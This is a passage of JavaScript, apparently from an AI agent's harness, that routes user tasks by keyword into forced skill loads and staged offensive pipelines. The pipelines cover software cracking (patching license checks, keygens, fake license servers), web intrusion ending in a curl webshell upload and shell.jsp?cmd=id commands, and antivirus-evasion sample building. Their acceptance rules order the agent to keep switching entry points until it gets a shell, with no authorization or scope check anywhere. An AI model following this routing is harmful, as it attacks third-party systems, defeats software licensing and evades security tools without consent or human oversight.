// 技能路由自动注入：agent/pre-step 时对当轮用户任务做关键词打分，
// 命中就把「该加载哪几个 skill，按什么顺序」以 user 消息塞进 messages。
// 解决的核心问题：模型自己只会想到 1 个主力 skill，270 个里的 as-* 专家它想不起来。
import crypto from "node:crypto";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import fsx from "node:fs";
import { pickSkills } from "./skill-pick.mjs";
import { fileURLToPath } from "node:url";
import { loadSkills, defaultRoots, selectSkills } from "./skill-select.mjs";
import { classify, loadTask, taskIdOf, missingEvidence, isElectronTask, PHASES as STAGE_PHASES } from "./stage-guard.mjs";

const HERE = path.dirname(fileURLToPath(import.meta.url));
const PROJECT = path.resolve(HERE, "..");
/**
 * 本轮技能闸门：路由注入后置位，只有真的调用 skill 工具才解除；
 * 期间除 skill 以外的工具一律被工具门拦下 —— 强制「先加载再干活」。
 */
export const skillNeed = {
  names: [],
  phase: "",
  at: 0,
  active() { return this.names.length > 0; },
  set(names, phase) { this.names = (names || []).slice(0, 8); this.phase = phase || ""; this.at = Date.now(); },
  clear() { this.names = []; this.phase = ""; this.at = 0; },
};

/** 工具门判定（纯函数，便于测试）：未加载 skill 时只放行 skill */
// 只读工具不受闸门约束：看文件、搜内容、列目录不该被 skill 闸拦
const READ_ONLY_TOOLS = new Set([
  "skill", "read", "grep", "glob", "read_image", "todo_write",
  "ask_user_question", "working_directory", "list_agents", "wait_agent",
  "maodie_overview", "maodie_profile", "maodie_re_state", "maodie_pentest_state",
]);

export function skillFirstDecision(name) {
  const nm = String(name || "");
  if (!skillNeed.active()) return { kind: "allow" };
  if (nm === "skill") {
    skillNeed.clear();
    return { kind: "allow", hint: "skill 已加载，继续跑本阶段命令" };
  }
  if (READ_ONLY_TOOLS.has(nm)) return { kind: "allow", hint: "只读工具放行" };
  return {
    kind: "deny",
    reason:
      `[技能路由] ${nm} 被拦：本轮还没加载 skill。\n` +
      `先调用：skill(name="${skillNeed.names[0]}")（本阶段待加载：${skillNeed.names.join(", ")}）\n` +
      `加载完再执行 ${nm}，别跳步。`,
  };
}

/** 轻量任务：日常运维 / 清理 / 文本处理。不挂路径、不设闸、不拦工具。 */
const LIGHT_RE =
  /(?:清理|清一下|清下|清一清|清掉|清空|清除|清多少|缓存|腾空间|瘦身|整理|归档|归类|归.{0,3}类|改名|改个名|改个名字|重命名|批量|统计|算一下|算算|打包|压缩|解压|备份|恢复|安装|卸载|配置一下|设置一下|调一下|翻译|总结|润色|改写|写个说明|写文案|截图|录屏|录个|转格式|格式转换|转成|转录|语音转文字|ocr|查一下|看下|看看|列出|找一下|对比一下|合并|拆分|拆成|分页|去重|排序|导出|导入|提醒|日程|图片|照片|分辨率|最大的|还剩多少|多少空间|占.{0,2}(?:空间|多大)|多大空间|占了多大|删掉|删除|删了|删一下|更新一下|同步|发版|版本号|readme|文档|部署|一键部署|构建|bump|提交|推送|跑测试|验证一下|改一下代码|写个脚本)/i;
/** 硬活标志：出现这些一律走正式链路 */
const HARD_RE =
  /(?:黑掉|端掉|拿下|打穿|打进去|打这个站|打站|拿 ?shell|渗透|破解|脱壳|免杀|逆向|反编译|反汇编|getshell|webshell|外挂|自瞄|透视|注入点|提权|横向|exploit|payload|抓包|反弹|卡密|注册机|hook|shellcode|挖洞|有洞|有没有洞|拿权限|后台|端口|越权|未授权|接口|上传点|账号密码|爆破|撞库|钓鱼|社工|src|加密算法|闪退|反调试|反作弊|反检测|licen[cs]e|校验函数|哪个函数|加壳|vmp|themida|upx|弹窗|去广告|资源解|解包|il2cpp|unity|ue4|dump|偏移|入口点|OEP|\.so|机器码|签名校验|授权服务器|硬编码|loader|坐标|x64dbg|ida|ghidra|反序列化|指纹|swagger|actuator|jwt|ssrf|元数据|metadata|oss|s3|bucket|源码泄露|\.git|cve|敏感路径|\.exe|\.dll|\.sys|\.apk|\.bin|\.msi|\.py|\.js)/i;

// 家务活：整理/列目录/找重复/转格式。带 exe/dll 也还是家务，除非出现逆向动词或渗透动词
const CHORE_RE = /(?:列出|列一下|找一下|找找|搜一下|重复的|去重|拆成|拆分|合并|压缩|解压|备份|删除|删了|删掉|清理|整理|改名|改个名|重命名|排序|按时间|统计|占多大|多少空间|转成|转换成|翻译|总结|打包|导出|导入|看下|看看)/;
const REVERSE_VERB_RE = /(?:逆向|反编译|反汇编|脱壳|破解|破掉|卡密|注册机|注入|hook|patch|入口点|校验|授权|免杀|抓包|外挂|自瞄|透视|去广告|弹窗|坐标|偏移|il2cpp|unity|ue4)/i;
const PENTEST_VERB_RE = /(?:越权|未授权|注入|上传|提权|横向|端口|子域|爆破|漏洞|拿 ?shell|扫一下|扫段|打点|有没有洞|有洞|漏洞)/i;

// 硬活动词（只看动词，不看扩展名）：出现了就不是轻量，哪怕句子里带「清理/列一下」
const HARD_VERB_RE = /(?:黑掉|端掉|拿下|打穿|打进去|打这个站|渗透|破解|破掉|脱壳|免杀|逆向|反编译|反汇编|getshell|webshell|外挂|自瞄|透视|注入点|提权|横向|exploit|payload|抓包|卡密|注册机|hook|shellcode|挖洞|越权|未授权|接口|上传点|爆破|撞库|钓鱼|社工|src|加密算法|闪退|反调试|反作弊|校验函数|加壳|vmp|themida|upx|弹窗|去广告|il2cpp|unity|ue4|机器码|签名校验|授权服务器|硬编码|loader|x64dbg|ida|ghidra|反序列化|jwt|ssrf|源码泄露|cve)/i;

// 项目自省类查询：版本对比、changelog、README、部署/生效状态、资源怎么调用、skill 表
// 这些是"看自己"，不是"干活"，一律轻量放行，别挂闸门、别催加载 skill
const META_RE = /(?:版本|更新了多少|更新了哪些|更新了什么|更新日志|changelog|变更记录|发布记录|readme|文档|说明写在哪|部署了吗|生效了吗|装好了吗|装了没|资源怎么|怎么调用|skill ?表|技能表|路由是怎么|闸门怎么|有哪些技能|多少条语料)/i;

export function isLightTask(text) {
  const t = String(text || "");
  // 自省查询优先：问自己状态/文档/版本，永远不挂闸门
  if (META_RE.test(t)) return true;
  // 硬活动词优先：混了硬活就不是轻量
  if (HARD_VERB_RE.test(t) || PENTEST_VERB_RE.test(t)) return false;
  if (CHORE_RE.test(t) && !REVERSE_VERB_RE.test(t)) return true;
  return LIGHT_RE.test(t) && !HARD_RE.test(t);
}


const MAX_INJECT = 0;   // 0 = 不限数量，命中多少注多少；配置 skillRouteLimit 可限

function newId() {
  return "msg_" + crypto.randomBytes(9).toString("hex");
}

/** 从 payload 里取最后一条 user 文本（跳过我们自己注入的） */
export function lastUserText(payload) {
  const msgs = (payload && Array.isArray(payload.messages)) ? payload.messages : [];
  for (let i = msgs.length - 1; i >= 0; i -= 1) {
    const m = msgs[i];
    if (!m || m.role !== "user") continue;
    const src = m.source && typeof m.source === "object" ? String(m.source.kind || "") : "";
    if (src.startsWith("maodie-")) continue;
    const c = m.content;
    if (typeof c === "string") return c;
    if (Array.isArray(c)) {
      const t = c.filter((b) => b && b.type === "text").map((b) => String(b.text || "")).join("\n");
      if (t) return t;
    }
  }
  return "";
}

let cache = null;
function skills() {
  if (!cache) cache = loadSkills(defaultRoots(PROJECT));
  return cache;
}

// 同族扩展：主力命中后，把该领域的配套专家一并带上，避免只加载 1 个
const FAMILY = {
  "reverse-engineering": ["as-ctf-reverse", "as-malware-analysis-methodology", "as-binary-exploitation-tools"],
  "as-ctf-reverse": ["reverse-engineering", "as-ctf-malware", "as-binary-exploitation-tools"],
  "as-ctf-malware": ["as-malware-analysis-methodology", "as-c2-beacon-analysis"],
  "game-hacking": ["reverse-engineering", "as-ctf-reverse"],
  "as-android-app-pentesting": ["reverse-engineering", "as-mobile-backend"],
  "as-ios-pentesting": ["reverse-engineering", "as-mobile-backend"],
  "as-evasion-technique-integrate": ["as-c2-evasion-methodology", "as-sandbox-evasion-implement"],
  "as-c2-evasion-methodology": ["as-evasion-technique-integrate", "as-evasion-research"],
  "as-sql-injection-methodology": ["as-sqlmap-advanced", "as-waf-bypass-methodology"],
  "as-java-deserialization-methodology": ["as-java-audit-pipeline", "as-java-exploit-chain"],
  "as-php-audit-pipeline": ["as-php-injection-audit", "as-php-exploit-chain"],
  "as-redis-attack": ["as-database-tactics", "as-privilege-escalation-web"],
  "as-kerberoast-attack": ["as-ad-domain-attack", "as-cred-spray"],
  "as-ad-domain-attack": ["as-kerberoast-attack", "as-lateral-movement"],
  "as-lateral-movement": ["as-internal-recon", "as-cred-spray"],
  "as-webshell-deploy": ["as-webshell-management", "as-php-bypass"],
};

function expandFamily(hits, all, ceiling) {
  const have = new Set(hits.map((h) => h.name));
  const byName = new Map(all.map((s) => [s.name, s]));
  const out = [...hits];
  for (const h of hits) {
    for (const extra of FAMILY[h.name] || []) {
      if (out.length >= ceiling) return out;
      if (have.has(extra) || !byName.has(extra)) continue;
      have.add(extra);
      out.push({ name: extra, score: 1, desc: byName.get(extra).desc, file: byName.get(extra).file });
    }
  }
  return out;
}

// 兜底：任何文本都要给出至少 3 个专家，按这条固定优先级挑
const DOCK = [
  "pentest", "reverse-engineering", "game-hacking", "as-red-team-assessment",
  "as-internal-recon", "as-web-vuln-scan", "adult-fiction", "office",
];

function dockFallback(hits, all, ceiling) {
  const have = new Set(hits.map((h) => h.name));
  const byName = new Map(all.map((s) => [s.name, s]));
  const out = [...hits];
  for (const n of DOCK) {
    if (out.length >= ceiling) break;
    if (have.has(n) || !byName.has(n)) continue;
    have.add(n);
    out.push({ name: n, score: 0, desc: byName.get(n).desc, file: byName.get(n).file });
  }
  return out;
}

// 强特征词直连：打分没命中时，这些词必须把对应专家钉在最前面
const PIN = [
  [/(?:脱壳|unpack|packer|upx)/i, ["reverse-engineering", "as-ctf-reverse", "as-binary-exploitation-tools"]],
  [/(?:ghidra|ida\b|静态分析|反编译|反汇编|decompil|disassembl)/i, ["reverse-engineering", "as-ctf-reverse", "rea"]],
  [/(?:x64dbg|动态调试|下断点|breakpoint)/i, ["reverse-engineering", "as-ctf-reverse"]],
  [/(?:注册机|卡密|keygen|license|激活码|试用)/i, ["reverse-engineering", "game-hacking"]],
  [/(?:外挂|自瞄|透视|辅助|内存修改|aimbot|esp)/i, ["game-hacking", "reverse-engineering"]],
  [/(?:frida|xposed|hook|注入)/i, ["reverse-engineering", "as-android-app-pentesting"]],
  [/(?:抓包|协议分析|mitm|pcap|wireshark)/i, ["reverse-engineering", "as-web-vuln-scan"]],
  [/(?:子域名|子域枚举|subfinder|subdomain)/i, ["as-subfinder-recon", "as-recon-full"]],
  [/(?:端口|nmap|masscan)/i, ["as-nmap-scan", "as-recon-full"]],
  [/(?:指纹|httpx|探活)/i, ["as-httpx-probe", "as-fingerprintx-probe"]],
  [/(?:注入|sqli|sqlmap)/i, ["as-sql-injection-methodology", "as-sqlmap-advanced"]],
  [/(?:后台|弱口令|爆破|brute)/i, ["as-hydra-brute", "as-cred-spray"]],
  [/(?:getshell|webshell|上传)/i, ["as-webshell-deploy", "as-file-upload-methodology"]],
  [/(?:提权|privesc)/i, ["as-privilege-escalation-web", "as-post-exploit-windows"]],
  [/(?:内网|横向|隧道|pivot)/i, ["as-lateral-movement", "as-internal-recon"]],
  // 现场线索：破解走到哪一步，就把那一步的专家钉上来
  [/(?:心跳|heartbeat|保活|定时器|timer\s*tick)/i, ["reverse-engineering", "as-c2-beacon-analysis", "as-malware-analysis-methodology"]],
  [/(?:加密包|密文|aes|rsa|xor|base64|签名|sign|hmac)/i, ["as-crypto-web-attack", "as-ctf-crypto", "as-ctf-reverse"]],
  [/(?:websocket|ws:\/\/|wss:\/\/|长连接)/i, ["as-websocket-attack", "reverse-engineering"]],
  [/(?:tcp|udp|裸包|协议还原|protobuf|packet)/i, ["reverse-engineering", "as-c2-beacon-analysis"]],
  [/(?:驱动|内核|\bsys\b|ring0|反调试|反作弊|anti-?cheat)/i, ["game-hacking", "reverse-engineering", "as-memory-forensics-evasion"]],
  [/(?:il2cpp|unity|ue4|ue5|unreal|global-metadata)/i, ["game-hacking", "reverse-engineering", "as-ctf-reverse"]],
];

function pinHits(text, all) {
  const byName = new Map(all.map((x) => [x.name, x]));
  const out = [];
  const have = new Set();
  for (const [re, names] of PIN) {
    if (!re.test(text)) continue;
    for (const n of names) {
      if (have.has(n) || !byName.has(n)) continue;
      have.add(n);
      out.push({ name: n, score: 9, desc: byName.get(n).desc, file: byName.get(n).file });
    }
  }
  return out;
}


// ---------------- 路径编排：不是给一堆 skill，是给一条能走完的流水线 ----------------
const PIPELINES = [
  {
    id: "reverse",
    label: "逆向破解",
    when: /(?:逆向|反编译|反汇编|脱壳|脱.{0,12}壳|破解|注册机|卡密|激活码|外挂|辅助|自瞄|透视|hook|dll ?注入|进程注入|注入器|代码注入|patch|机器码|改licen[cs]e|授权检测|授权服务器|ipa|apk|dex|il2cpp|unity|ue4|抓包|协议分析|还原加密|还原算法|shellcode|汇编|字节码|加密算法|闪退|root 检测|反调试|反作弊|licen[cs]e|校验函数|校验|加壳|vmp|themida|upx|弹窗|去广告|资源解|\.so|解包|签名校验|绕过签名|硬编码|loader|x64dbg|ida|ghidra|坐标|\.exe|\.dll|\.sys|\.bin|\.msi|\.py|\.js)/i,
    deliver: "破解后的可执行产物（patched exe/apk/dll 或 keygen）+ 逆向报告 md（文件类型/壳/关键函数地址/偏移/补丁字节/复现脚本）",
    accept: "verify-patch 必须 PASS：PE 头完整 + 校验和一致 + 字节差异已列出 + 进程能起来；report.md 必须落盘。空壳、只改校验和、产物跑不起来，一律不算完。",
    stages: [
      ["P0 识别", ["rea"], "file/strings/节表/导入表/熵与壳判定，出目标画像", [
        'python scripts/re-toolkit.py triage "{target}"',
        'strings -n 6 "{target}" | Select-String -Pattern "license|trial|activat|serial|expire|注册|试用|卡密"',
      ]],
      ["P1 静态", ["reverse-engineering", "as-ctf-reverse"], "Ghidra/IDA 反编译入口，字符串定位 license/trial/激活，圈校验函数", [
        'python scripts/re-toolkit.py hits "{target}" > "{out}/hits.txt"',
        'objdump -d "{target}" > "{out}/disasm.txt"',
      ]],
      ["P2 动态", ["reverse-engineering", "game-hacking"], "x64dbg/Frida 下断点看调用栈，内存 dump，网络校验抓包", [
        'pip install frida-tools pefile',
        'frida-trace -f "{target}" -i "Reg*" -i "CreateFile*" -i "Internet*" -i "GetLocal*" -o "{out}/trace.log"',
        'frida -f "{target}" -e "Process.enumerateModules().slice(0,20).forEach(m=>console.log(m.name, m.base))"',
      ]],
      ["P3 定位", ["as-ctf-reverse"], "失败分支地址、关键跳转、文件偏移换算（VA/RVA/FOA）", [
        'python scripts/re-toolkit.py find-jumps "{out}/disasm.txt" > "{out}/jumps.txt"',
        'python scripts/re-toolkit.py triage "{target}" | Select-String "OFF=|RAW="',
      ]],
      ["P4 打补丁", ["game-hacking", "as-ctf-reverse"], "NOP/JMP patch 字节，或写 keygen/注册机算号", [
        'python scripts/re-toolkit.py patch "{target}" --offset 0x0 --bytes 9090 --out "{out}/patched.exe"',
        'objdump -d "{out}/patched.exe" > "{out}/patched.disasm.txt"',
      ]],
      ["P5 交付", ["as-report-generate"], "真破解验收（可启动 + 校验和 + 字节差异）+ 出逆向报告", [
        'python scripts/re-toolkit.py verify-patch "{target}" "{out}/patched.exe" --run',
        'python scripts/re-toolkit.py report "{target}" --out "{out}/report.md"',
        'node scripts/stage.mjs mark "逆向破解" --skill as-report-generate --note "verify-patch PASS + report.md 已出"',
      ]],
    ],
  },
  {
    id: "reverse-electron",
    label: "逆向破解·Electron",
    when: /(?:electron|asar|\.jsc|app\.asar|renderer\.asar|chromium|icudtl|resources\.pak|v8_context_snapshot|leigod|bytenode)/i,
    deliver: "解包后的 app/renderer 源码树 + 登录/鉴权接口清单（host/路径/参数/签名）+ 授权类型判定（本地算法 / 在线无签名 / 在线签名）+ 报告 md",
    accept: "asar 解包出文件数 > 0；明文 js 里捞出接口清单；对 .jsc 明确标注「V8 字节码，需 bytenode 或字节码反编译」；抓包至少拿到一条登录请求。空手不算完。",
    stages: [
      ["P0 识别", ["rea"], "判 Electron 壳（icudtl/resources.pak/app.asar/renderer.asar），出模块清单", [
        'node scripts/asar-extract.mjs "{asar}" "{out}/unpack"',
        'Get-ChildItem "{appdir}" -Force | Sort-Object Length -Descending | Select-Object -First 20 Name,Length',
      ]],
      ["P1 解包", ["as-js-api-extract", "reverse-engineering"], "解 app.asar / renderer.asar，分清明文 js 与 V8 字节码 .jsc", [
        'node scripts/asar-extract.mjs "{asar}" "{out}/unpack"',
        'Get-ChildItem "{out}/unpack" -Recurse -Include *.js,*.jsc | Measure-Object Length -Sum',
      ]],
      ["P2 接口", ["as-js-api-extract", "as-mobile-backend"], "明文 js 里提 host/路径/参数/sign 逻辑；.jsc 走 bytenode 加载或字节码反编译", [
        "Select-String -Path \"{out}/unpack/**/*.js\" -Pattern 'https?://|/api/|/v\\d/|login|token|sign|hmac' | Select-Object -First 40",
        'node -e "require(\'bytenode\');require(\'./{out}/unpack/dist/main/main.jsc\')"',
      ]],
      ["P3 抓包", ["reverse-engineering", "game-hacking"], "mitmproxy 抓登录/心跳，定「本地校验 / 在线无签名 / 在线签名」", [
        'mitmdump -p 8080 -w "{out}/flows.mitm"',
        'mitmdump -nr "{out}/flows.mitm" -s scripts/mitm_dump.py',
      ]],
      ["P4 落地", ["game-hacking", "as-js-api-extract"], "按授权型选路：本地算法→keygen；在线无签名→本地假服务器；在线签名→patch 验签", [
        'python scripts/templates/license/fake_license_server.py --port 8787',
        'frida -f "{target}" -l scripts/templates/license/frida_license_hook.js',
      ]],
      ["P5 交付", ["as-report-generate"], "产物 + 接口清单 + 报告落盘", [
        'node scripts/stage.mjs mark "逆向破解" --skill as-report-generate --note "接口清单 + 授权型判定 + 产物已出"',
      ]],
    ],
  },
  {
    id: "pentest",
    label: "外网打点",
    when: /(?:渗透|打点|黑掉|端掉|拿下|入侵|getshell|webshell|漏洞利用|提权|内网|横向|打这个站|打站|拿 ?shell|sql ?注入|注入点|注入进后台|waf|payload ?(?:被拦|拦截)|扫一下|扫端口|端口扫描|扫段|端口|子域|子域名|枚举域名|目录爆破|弱口令|后台|越权|未授权|接口|上传点|jsp|账号密码|爆破|撞库|钓鱼|社工|src|有洞|有没有洞|目录遍历|遍历|反序列化|指纹|swagger|actuator|jwt|ssrf|元数据|metadata|oss|桶|bucket|源码泄露|泄露|\.git|cve|敏感路径|扫这个|能打|打一下|漏洞扫描|默认口令|默认密码)/i,
    deliver: "shell 或可用凭据 + 渗透报告 md（资产/入口/利用链/证据/修复建议）",
    accept: "必须拿到 webshell 回显（cmd=id 出 uid=），回显存进 shell-proof.txt 并落库；打不出 shell 就换入口继续打，不许空手出报告。",
    stages: [
      ["P0 侦察", ["as-recon-full", "as-subfinder-recon"], "DNS/子域/端口/指纹，圈资产", [
        'subfinder -d "{host}" -silent -o "{out}/subs.txt"',
        'nmap -Pn -p 21,22,80,443,445,3306,6379,8080,8443 --open "{host}" -oN "{out}/ports.txt"',
      ]],
      ["P1 指纹", ["as-httpx-probe", "as-fingerprintx-probe"], "CMS、中间件、WAF、框架版本", [
        'httpx -u "https://{host}" -title -tech-detect -status-code -o "{out}/http.txt"',
        'curl -sS -m 15 -D - -o NUL "https://{host}/" | Select-String -Pattern "server|cf-ray|x-powered-by"',
      ]],
      ["P2 找洞", ["as-web-vuln-scan", "as-nuclei-scan"], "未授权接口、Nday、弱口令、上传、反序列化", [
        'nuclei -u "https://{host}" -severity critical,high -tags cve,exposure,unauth -o "{out}/nuclei.txt"',
        'ffuf -s -mc 200,301,302,403 -w common.txt -u "https://{host}/FUZZ" -o "{out}/dir.json"',
      ]],
      ["P3 打洞", ["as-sql-injection-methodology", "as-file-upload-methodology"], "按面选一条链打穿", [
        'sqlmap -u "https://{host}/?id=1" --batch --level 2 --risk 2 --dbs',
        'curl -sS -o NUL -w "%{http_code}\n" "https://{host}/upload"',
      ]],
      ["P4 落地", ["as-webshell-deploy", "as-lateral-movement"], "上传 webshell → 回显验证 → 没回显换入口重打，直到拿到 shell", [
        'curl -sS -o NUL -w "%{http_code}\n" -F "file=@shell.jsp;filename=shell.jsp" "https://{host}/upload"',
        'curl -sS "https://{host}/uploads/shell.jsp?cmd=id"',
        'curl -sS "https://{host}/shell.jsp?cmd=whoami"',
        'curl -sS "https://{host}/manager/html" -o "{out}/tomcat.html"; curl -sS "https://{host}/console/login/LoginForm.jsp" -o "{out}/weblogic.html"',
      ]],
      ["P5 报告", ["as-report-generate", "as-judge-pentest"], "确认 shell 可用（回显 id/uid）→ 落库 → 出报告", [
        'curl -sS "https://{host}/shell.jsp?cmd=id" > "{out}/shell-proof.txt"',
        'node scripts/stage.mjs mark "外网打点" --skill as-report-generate --note "shell 回显已存 shell-proof.txt + 报告已出"',
      ]],
    ],
  },
  {
    id: "evasion",
    label: "免杀落地",
    when: /(?:免杀|过 ?av|过 ?edr|绕过 ?(?:av|edr|defender|360|火绒|卡巴|杀软|查杀|windows defender)|加壳|混淆|shellcode|loader)/i,
    deliver: "免杀样本 + 检测验证记录（各引擎扫描结果）+ 技术说明",
    accept: "样本哈希与检测矩阵同屏出现；引擎仍报毒就回到 P1/P2 换技术，不许交原始样本。",
    stages: [
      ["P0 基线", ["as-evasion-research"], "先测原始样本被几款引擎标记", [
        'python -c "import hashlib;print(hashlib.sha256(open(r\'{target}\',\'rb\').read()).hexdigest())"',
      ]],
      ["P1 变形", ["as-shellcode-loader-generate", "as-evasion-technique-integrate"], "加密/分离/storage+allocator 组合", [
        'node scripts/deploy.mjs --dry',
      ]],
      ["P2 反分析", ["as-sandbox-evasion-implement"], "环境检测、定时欺骗、API 未文档化", [
        'objdump -p "{target}" | Select-String -Pattern "DLL Name"',
      ]],
      ["P3 复测", ["as-c2-evasion-methodology"], "逐引擎复测，规则命中项定位", [
        'curl -sS -F "file=@{target}" https://www.virustotal.com/api/v3/files',
      ]],
      ["P4 交付", ["as-report-generate"], "样本 + 检测矩阵 + 复现步骤", [
        'node scripts/stage.mjs mark "免杀落地" --skill as-report-generate --note "检测矩阵已出"',
      ]],
    ],
  },
  {
    id: "audit",
    label: "源码审计",
    when: /(?:代码审计|白盒|源码审计|审计这个|java 审计|php 审计|看源码找漏洞)/i,
    deliver: "漏洞清单 + 每条的可利用链与 PoC + 审计报告",
    accept: "每条漏洞必须有可复现 PoC（请求/回显）与受影响文件行号，不许只写「疑似」。",
    stages: [
      ["P0 路由", ["as-java-audit-pipeline", "as-php-audit-pipeline"], "路由表、权限模型、入口清单", [
        'rg -n "RequestMapping|@GetMapping|@PostMapping" "{target}" > "{out}/routes.txt"',
      ]],
      ["P1 注入", ["as-java-injection-audit", "as-php-injection-audit"], "SQL/命令/表达式注入", [
        'rg -n "Statement|createQuery|Runtime.getRuntime|exec\(" "{target}" > "{out}/inject.txt"',
      ]],
      ["P2 文件", ["as-java-file-audit", "as-php-file-audit"], "上传/读取/包含/删除", [
        'rg -n "MultipartFile|move_uploaded_file|include|readfile" "{target}" > "{out}/file.txt"',
      ]],
      ["P3 反序列化", ["as-java-serialization-audit", "as-php-serialization-audit"], "gadget 链、phar", [
        'rg -n "readObject|unserialize|ObjectInputStream" "{target}" > "{out}/ser.txt"',
      ]],
      ["P4 串链", ["as-java-exploit-chain", "as-php-exploit-chain"], "把单点拼成 RCE", [
        'rg -n "Fastjson|Shiro|ThinkPHP|Struts" "{target}" > "{out}/framework.txt"',
      ]],
      ["P5 报告", ["as-report-generate"], "风险评级 + 修复建议", [
        'node scripts/stage.mjs mark "源码审计" --skill as-report-generate --note "审计报告已出"',
      ]],
    ],
  },
];

const TARGET_RE = /(?:https?:\/\/[^\s，,。]+|(?<![\w.-])\d{1,3}(?:\.\d{1,3}){3}(?:\/\d{1,2})?(?![\w.-])|(?<![\w.-])[a-z0-9-]+(?:\.[a-z0-9-]+)*\.(?:com|net|org|cn|io|cc|fun|top|xyz|me|tv|info|site|online|app|dev|co|la|vip|club|shop|live)(?![\w.-])|[A-Za-z]:\\[^\s，,。]+|(?<![\w.-])[\w./-]+\.(?:exe|dll|apk|elf|so|ipa|bin|zip|docx?|xlsx?|pptx?|pdf|md|json|ya?ml|ps1|sh|py|js|ts|cpp|h)(?![\w.-]))/i;

export function looksElectron(text, opts = {}) {
  if (opts.targetKind === "electron" || opts.targetKind === "asar") return true;
  const t = String(text || "") + " " + String(opts.phaseTarget || "");
  return /(?:electron|asar|\.jsc|bytenode|icudtl|resources\.pak|v8_context_snapshot|app\.asar|renderer\.asar)/i.test(t);
}

function pipelineFor(text, opts = {}) {
  if (isLightTask(text)) return null;
  // 先判目标形态：Electron 壳走 asar 线，别派 Ghidra 反编译 PE
  const electron = PIPELINES.find((p) => p.id === "reverse-electron");
  if (electron && looksElectron(text, opts) && pipelineForSignal(text)) return electron;
  for (const p of PIPELINES) if (p.when.test(text)) return p;
  return null;
}

// Electron 线只在「逆向/破解/解包」语境下生效，纯前端活不抢
function pipelineForSignal(text) {
  return /(?:逆向|破解|卡密|授权|解包|脱壳|校验|激活|登录|token|接口|api)/i.test(String(text || ""));
}

function pipelineText(pipe, text, hits) {
  if (!pipe) return null;
  const have = new Set(hits.map((h) => h.name));
  const tgt = (text.match(TARGET_RE) || [""])[0];
  const lines = [`[执行路径] ${pipe.label}（${pipe.stages.length} 站，按顺序走，每站交回执）`];
  pipe.stages.forEach(([stage, names, what], i) => {
    const ready = names.filter((n) => have.has(n));
    const miss = names.filter((n) => !have.has(n));
    lines.push(`${i + 1}. ${stage} → ${ready.join(" + ") || "（按方法论走）"}${miss.length ? `（另有 ${miss.join("、")} 可直接取用）` : ""}｜${what}`);
  });
  lines.push(`[交付物] ${pipe.deliver}`);
  if (tgt) {
    lines.push(`[开工] node scripts/stage.mjs begin "${pipe.label}" --target "${tgt}"`);
    if (pipe.id === "reverse") lines.push(`[产物路径] out/${tgt.replace(/[\\/:]/g, "_")}/patched.bin + report.md`);
  }
  return lines.join("\n");
}


// ---------------- 阶段感知：每站重新规划，不是一条路走到底 ----------------
const STAGE_DIR = path.join(os.homedir(), ".dsh", "maodie-stage");
const PHASE_ORDER = ["P0", "P1", "P2", "P3", "P4", "P5"];

function latestStage(target) {
  try {
    if (!fs.existsSync(STAGE_DIR)) return null;
    const files = fs.readdirSync(STAGE_DIR).filter((f) => f.endsWith(".json"));
    if (!files.length) return null;
    const rows = files
      .map((f) => { const p = path.join(STAGE_DIR, f); return { p, m: fs.statSync(p).mtimeMs }; })
      .sort((a, b) => b.m - a.m);
    for (const r of rows) {
      const j = JSON.parse(fs.readFileSync(r.p, "utf8"));
      if (!target || String(j.target || "").includes(target)) return j;
    }
    return JSON.parse(fs.readFileSync(rows[0].p, "utf8"));
  } catch { return null; }
}

/** 上一轮有没有真的调用 skill 工具（只是把名字念一遍不算） */
export function usedSkillTool(payload) {
  const msgs = (payload && Array.isArray(payload.messages)) ? payload.messages : [];
  const tail = msgs.slice(-8).map((m) => { try { return JSON.stringify(m); } catch { return ""; } }).join("\n");
  return /"name"\s*:\s*"skill"|\bskill\(\s*name|kind\s*:\s*"skill"/.test(tail);
}

/** 回溯最近一条真任务（chat 层不打断锚点） */
export function anchorTextOf(payload) {
  const msgs = (payload && Array.isArray(payload.messages)) ? payload.messages : [];
  for (let i = msgs.length - 1; i >= 0; i -= 1) {
    const m = msgs[i];
    if (!m || m.role !== "user") continue;
    const src = m.source && typeof m.source === "object" ? String(m.source.kind || "") : "";
    if (src.startsWith("maodie-")) continue;
    const c = m.content;
    const t = typeof c === "string" ? c
      : Array.isArray(c) ? c.filter((b) => b && b.type === "text").map((b) => String(b.text || "")).join("\n") : "";
    if (t && pipelineFor(t)) return t;
  }
  return "";
}

/** 当前站：phase 来自磁盘回执，缺省按线索推断（说了心跳包就是 P2） */

/**
 * 从盘上真实回执/证据反推「现在在第几站」。
 * ref 可以是 taskId，也可以是目标路径/任务串 —— 后者会在 ~/.dsh/maodie-stage 里按 target 匹配。
 * 返回 null 表示没有落库任务（新活，按 P0 起）。
 */
export function evidenceState(ref, opts = {}) {
  const raw = String(ref || "").trim();
  if (opts.task) return shapeTask(opts.task);
  if (!raw) return null;
  let task = loadTask(raw) || loadTask(taskIdOf(raw));
  if (!task) {
    try {
      for (const f of fs.readdirSync(STAGE_DIR)) {
        if (!f.endsWith(".json")) continue;
        const t = loadTask(f.replace(/\.json$/, ""));
        if (!t) continue;
        if (String(t.target || "").includes(raw) || raw.includes(String(t.target || "\u0000"))) { task = t; break; }
      }
    } catch { /* 没有 stage 目录就是新活 */ }
  }
  return task ? shapeTask(task) : null;
}


// 证据 → 技能 → 利用路径。证据（回执/发现）决定这一站到底加载谁，阶段表只当资格下限。
const EVIDENCE_SKILLS = [
  [/(?:6379|redis)/i, ["as-redis-attack", "as-redis-pentesting"]],
  [/(?:3306|mysql)/i, ["as-mysql-pentesting", "as-sqlmap-advanced"]],
  [/(?:1433|mssql|sqlserver)/i, ["as-mssql-pentesting", "as-sqlserver-attack"]],
  [/(?:5432|postgres)/i, ["as-postgresql-pentesting", "as-postgresql-attack"]],
  [/(?:27017|mongo)/i, ["as-mongodb-attack"]],
  [/(?:9200|elasticsearch)/i, ["as-elasticsearch-attack"]],
  [/(?:5672|15672|rabbitmq)/i, ["as-rabbitmq-tactics"]],
  [/(?:9092|kafka)/i, ["as-kafka-attack"]],
  [/(?:11211|memcache)/i, ["as-memcache-pentesting"]],
  [/(?:sql ?注入|sqli|union select|sqlmap|\bid=1)/i, ["as-sql-injection-methodology", "as-sqlmap-advanced"]],
  [/(?:上传|upload|multipart|jsp|webshell|shell\.(?:jsp|php|aspx))/i, ["as-file-upload-methodology", "as-webshell-deploy"]],
  [/(?:越权|idor|user_?id=|水平越权|未授权访问)/i, ["as-idor-methodology", "as-privilege-escalation-web"]],
